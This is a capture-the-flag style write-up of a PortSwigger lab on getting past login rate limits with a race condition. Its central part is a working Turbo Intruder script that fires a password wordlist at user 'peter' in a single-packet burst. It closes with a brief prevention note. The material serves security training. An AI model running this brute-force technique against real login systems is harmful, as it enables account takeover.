# Lab 02 — Bypassing rate limits via race conditions

![Status: Solved](../../assets/badges/Status-Solved.svg)
![Platform: PortSwigger Academy](../../assets/badges/Platform-PortSwigger_Academy.svg)
![Category: Race Conditions](../../assets/badges/Category-race-conditions.svg)
![Difficulty: Practitioner](../../assets/badges/Difficulty-Practitioner.svg)

[Italiano](../../race-conditions/02-bypassing-rate-limits-via-race-conditions.md) · **English** · [Module index](README.md) · [Main index](../../README.en.md) · [Cheatsheet](../cheatsheets/)

| Field | Detail |
| :--- | :--- |
| **Status** | Solved |
| **Difficulty** | Practitioner |
| **Time spent** | about 5 minutes on the lab timer (plus an untimed Python refresher beforehand) |
| **Session note** | password brute-force with a gate + single packet attack |
| **Tool** | Burp Suite — Turbo Intruder |
| **Class** | Race Condition / Rate Limit Bypass (CWE-307 / CWE-362) |

## Summary

Solved with 10 minutes left on the 15-minute timer. I had to take a moment to refresh how to actually write Python, since until now I had only ever read it, not written it. After 10 minutes of refreshing, I wrote a script and it worked on the first try (really the second, since on the first I had picked the wrong script by mistake). The lab was a lot of fun even though it was easy, because I had to "relearn" how to use Python and not just read it — the only real difficulty was indentation, since when I read code my brain skips over it automatically.

## Mechanism & Attack

Turbo Intruder script (Python), with my original comments:

```python
def queueRequests(target, wordlists):
    with open(r"C:\Users\Lorenzo\Documents\appunti-bugbounty\cartella di txt di testo per i lab\123123.txt") as f:
        # this is where I find out it's better to put r before the "" so it takes everything literally
        parole = f.read().splitlines()

    engine = RequestEngine(endpoint=target.endpoint,
                            concurrentConnections=100,
                            engine=Engine.BURP2
                            )

    for password in parole:
        engine.queue(target.req.replace('peter', password), gate='race1')

    # trying to write Python for the first time (apart from something on Colab)
    # the lab's logic is extremely simple, the problem is I've never written it, I keep thinking

    engine.openGate('race1')


def handleResponse(req, interesting):
    # if req.response.status == 302:
    table.add(req)
# after the 9 most demanding minutes of my life I managed to understand that I have to get
# indentation into my head, otherwise it doesn't work the way it should
# ok, now I understand indentation better, starting the test
# testing without the if first
```

Every request with a password from the wordlist goes into the same `gate` and is fired together with `engine.openGate('race1')`: Turbo Intruder sends them in the same TCP window (single packet attack), so the login rate limit — which counts attempts within a time window — sees them arrive as a single block instead of dozens of failed requests in sequence, and never kicks in.

Result: one response in the table has a different status from the rest (302 instead of 200) — that's the right password for user `peter`.

## Prevention & VDP Notes

- The lockout after too many attempts must be applied per account, atomically (a lock or a database-level
  uniqueness/counter constraint), not by counting HTTP requests one by one as they arrive.
